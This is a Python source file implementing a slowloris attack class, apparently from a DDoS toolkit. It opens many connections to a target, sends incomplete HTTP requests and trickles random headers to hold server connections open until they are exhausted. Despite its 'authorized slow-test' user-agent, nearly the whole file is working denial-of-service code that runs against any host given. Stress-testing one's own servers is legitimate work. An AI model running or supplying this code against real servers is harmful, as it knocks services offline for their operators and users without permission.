from __future__ import annotations

import asyncio
import random
import ssl
import time
from typing import Any
from urllib.parse import urlsplit

from attack.base import BaseAttacker


class SlowlorisAttack(BaseAttacker):
    name = "slowloris"
    description = "Partial HTTP header flow for controlled slow-connection tests"

    async def run(
        self,
        target: str = "",
        port: int | None = None,
        connections: int = 20,
        rate: int = 10,
        timeout: float = 120,
        header_interval: float = 5.0,
        verify_tls: bool = True,
        run_id: str = "",
        **kwargs: Any,
    ) -> None:
        parsed = urlsplit(target if "://" in target else f"//{target}")
        scheme = parsed.scheme or ("https" if port == 443 else "http")
        host = parsed.hostname or target
        destination_port = parsed.port or port or (443 if scheme == "https" else 80)
        path = parsed.path or "/"
        ssl_context = None
        if scheme == "https":
            ssl_context = ssl.create_default_context() if verify_tls else ssl._create_unverified_context()
        durations: list[float] = []
        error_types: dict[str, int] = {}

        async def hold_connection(index: int) -> None:
            opened = time.monotonic()
            writer: asyncio.StreamWriter | None = None
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(
                        host,
                        destination_port,
                        ssl=ssl_context,
                        server_hostname=host if ssl_context else None,
                    ),
                    timeout=min(10.0, timeout),
                )
                # Deliberately omit the final blank line. This is an actual partial
                # request, not a slow response reader.
                assert writer is not None
                initial = (
                    f"GET {path} HTTP/1.1\r\n"
                    f"Host: {host}\r\n"
                    "User-Agent: ddos-toolkit-authorized-slow-test/2\r\n"
                    "Accept: */*\r\n" + (f"X-DDoS-Run-ID: {run_id}\r\n" if run_id else "")
                ).encode()
                writer.write(initial)
                await writer.drain()
                self.session.stats.requests_attempted += 1
                self.session.stats.packets_sent += 1
                self.session.stats.packets_local_sent += 1
                self.session.stats.bytes_sent += len(initial)
                while not self.session.is_stopped and time.monotonic() - opened < timeout:
                    await self.session._pause_event.wait()
                    header = f"X-Keep-{index}: {random.randint(1, 999999)}\r\n".encode()
                    writer.write(header)
                    await writer.drain()
                    self.session.stats.bytes_sent += len(header)
                    await asyncio.sleep(header_interval)
                self.session.stats.passed_count += 1
            except TimeoutError:
                self.session.stats.errors += 1
                error_types["timeout"] = error_types.get("timeout", 0) + 1
            except (ConnectionError, OSError, ssl.SSLError) as exc:
                self.session.stats.errors += 1
                key = type(exc).__name__
                error_types[key] = error_types.get(key, 0) + 1
            finally:
                durations.append(time.monotonic() - opened)
                if writer:
                    writer.close()
                    try:
                        await writer.wait_closed()
                    except (ConnectionError, ssl.SSLError):
                        pass

        tasks = []
        spawn_interval = 1.0 / max(1, rate)
        for index in range(connections):
            if self.session.is_stopped:
                break
            tasks.append(asyncio.create_task(hold_connection(index)))
            await asyncio.sleep(spawn_interval)
        self.session._connection_durations = durations
        self.session._error_types = error_types
        try:
            await self.session.wait_for_stop()
        finally:
            for task in tasks:
                task.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)
            self.session.stats.error_types = dict(error_types)
